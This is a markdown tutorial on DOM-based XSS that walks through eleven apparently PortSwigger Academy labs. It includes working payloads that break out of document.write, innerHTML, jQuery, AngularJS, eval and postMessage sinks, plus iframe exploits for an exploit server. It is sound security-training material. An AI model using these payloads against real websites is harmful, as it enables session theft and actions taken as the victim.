[Home](../README.md) / [Web security](README.md) / Browser attacks

# DOM-based XSS

| Reference | Details |
|---|---|
| **Summary** | Client-side JavaScript passes untrusted input to an unsafe function. |
| **Impact** | Session theft, data disclosure and actions performed as the victim. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | `location`, `postMessage`, `document.write`, `innerHTML`, `eval`, jQuery selectors |
| **Tools** | DOM Invader, browser developer tools |
| **Remediation** | Avoid unsafe sinks such as `innerHTML` and `eval`, and validate the origin of web messages. |
| **Practice** | 11 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [How to test](#how-to-test) · [Labs: common sinks](#labs-common-sinks) · [Labs: third-party libraries](#labs-third-party-libraries) · [Labs: reflected and stored DOM XSS](#labs-reflected-and-stored-dom-xss) · [Labs: web messages](#labs-web-messages) · [Mitigation](#mitigation)

## Description

The DOM is the browser's live model of a page, which JavaScript can read and change.

- A **source** is where the script reads input, such as `location.search`.
- A **sink** is a function that can run or display that input, such as `document.write`.

DOM XSS happens when input travels from a source to a sink without being made safe.

## Impact

- Data theft, actions performed as the victim and account takeover, as with other XSS types.
- The payload may never reach the server, for example after `#` in a URL, so logs and firewalls can miss it.

## How to test

You need a browser with developer tools. Burp Suite can do much of the scanning.

### HTML sinks

1. Put a random word in the source, for example in the URL.
2. Search for it with developer tools. **View source** does not show changes made by JavaScript.
3. Look at where it appears, such as inside a quoted attribute.
4. Try to break out of that place.

Browsers may URL-encode `location.search` and `location.hash`. If the value stays encoded, the attack is unlikely to work.

### JavaScript sinks

1. Find where the code reads the source.
2. Add a breakpoint in the debugger and follow the value.
3. When it reaches a sink, check its content and adjust your input.

### DOM Invader

This extension comes with Burp's built-in browser. It helps find DOM XSS, including through web messages and prototype pollution.

## Labs: common sinks

Select a lab to open its steps.

<details>
<summary><b>Lab 1: document.write with location.search</b></summary>

**Goal:** Show an alert.

**Method:** The search term is written inside an image tag, so the payload closes the tag first.

**Steps**

1. Search for a random word and inspect the page. It is inside an `img src` attribute.
2. Search for:

```html
"><svg onload=alert(1)>
```

</details>

<details>
<summary><b>Lab 2: document.write inside a select element</b></summary>

**Goal:** Show an alert from the stock checker.

**Method:** `storeId` is read from the URL and written into a select element, so the payload closes that element first.

**Steps**

1. Open a product and add `&storeId=abcd` to the URL. The word appears in the list.
2. Change it to:

```text
product?productId=1&storeId=abcd</select><img src=1 onerror=alert(1)>
```

</details>

<details>
<summary><b>Lab 3: innerHTML with location.search</b></summary>

**Goal:** Show an alert.

**Method:** `innerHTML` does not run `script` elements, but event handlers on an image do run.

**Steps**

1. Search for:

```html
<img src=1 onerror=alert(1)>
```

2. The image can't load, so its error event runs.

</details>

## Labs: third-party libraries

<details>
<summary><b>Lab 4: jQuery link address</b></summary>

**Goal:** Make the **Back** link show the page's cookie.

**Method:** The link address is taken from the URL:

```javascript
$('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
```

**Steps**

1. Open the feedback page and find `returnPath` in the URL.
2. Change it to `returnPath=javascript:alert(document.cookie)`.
3. Click **Back**.

</details>

<details>
<summary><b>Lab 5: jQuery hashchange event</b></summary>

**Goal:** Call `print()` in the victim's browser.

**Method:** The fragment is passed to a jQuery selector, and vulnerable versions create HTML from it.

```javascript
$(window).on('hashchange', function(){
  var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
  if (post) post.get(0).scrollIntoView();
});
```

**Steps**

1. In the console, run `window.location.hash.slice(1)` to see the value it reads.
2. Put this on the exploit server. It changes the hash without any help from the victim:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>
```

3. Deliver it.

</details>

<details>
<summary><b>Lab 6: AngularJS expression</b></summary>

**Goal:** Show an alert although angle brackets are encoded.

**Method:** Pages with `ng-app` evaluate expressions inside `{{ }}`.

**Steps**

1. Search the page source for `ng-app`. Other hints are `ng-controller`, `ng-model`, `ng-repeat`, `ng-bind` and `ng-if`.
2. Search for:

```text
{{$on.constructor('alert(1)')()}}
```

</details>

## Labs: reflected and stored DOM XSS

<details>
<summary><b>Lab 7: Reflected DOM XSS</b></summary>

**Goal:** Show an alert.

**Method:** The search term is returned in JSON and passed to `eval()`. Quotes are escaped, but backslashes are not.

**Steps**

1. Search for a word and find it in the JSON response.
2. Open `searchResults.js` and find `eval()`.
3. Search for:

```text
\"-alert(1)}//
```

4. The response becomes:

```json
{"searchTerm":"\\"-alert(1)}//", "results":[]}
```

Your backslash cancels the site's one, so the quote closes the string. `}` ends the object and `//` hides the rest.

</details>

<details>
<summary><b>Lab 8: Stored DOM XSS</b></summary>

**Goal:** Show an alert from a comment.

**Method:** Angle brackets are encoded with `replace()`, which changes only the first match.

**Steps**

1. Post this comment:

```html
<><img src=1 onerror=alert(1)>
```

2. Return to the blog post.

</details>

## Labs: web messages

Pages can talk to each other with `postMessage`. A vulnerability exists when a page does not validate the sender.

<details>
<summary><b>Lab 9: Message placed into the page</b></summary>

**Goal:** Call `print()`.

**Method:** The message is inserted as HTML without validating its origin.

**Steps**

1. Find `addEventListener('message'` in the home page's source.
2. Put this on the exploit server and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')"></iframe>
```

</details>

<details>
<summary><b>Lab 10: Message used as a URL</b></summary>

**Goal:** Call `print()`.

**Method:** The message is accepted as a URL if it contains `http:` at any position, so the value can be placed in a trailing comment.

```javascript
window.addEventListener('message', function(e) {
  var url = e.data;
  if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
  }
}, false);
```

**Steps**

1. Put this on the exploit server and deliver it:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
```

</details>

<details>
<summary><b>Lab 11: Message read with JSON.parse</b></summary>

**Goal:** Call `print()`.

**Method:** The page parses JSON messages. For the type `load-channel`, it loads the supplied URL in an iframe:

```javascript
case "load-channel":
  ACMEplayer.element.src = d.url;
  break;
```

**Steps**

1. Put this on the exploit server and deliver it:

```html
<iframe src=https://YOUR-LAB-ID.web-security-academy.net/ onload='this.contentWindow.postMessage("{\"type\":\"load-channel\",\"url\":\"javascript:print()\"}","*")'></iframe>
```

</details>

## Mitigation

Use the same steps as for [XSS](19-cross-site-scripting.md). For web messages, also check the sender's origin.

---

Previous: [Cross-site scripting (XSS)](19-cross-site-scripting.md) | Next: [Content Security Policy (CSP)](21-content-security-policy.md)
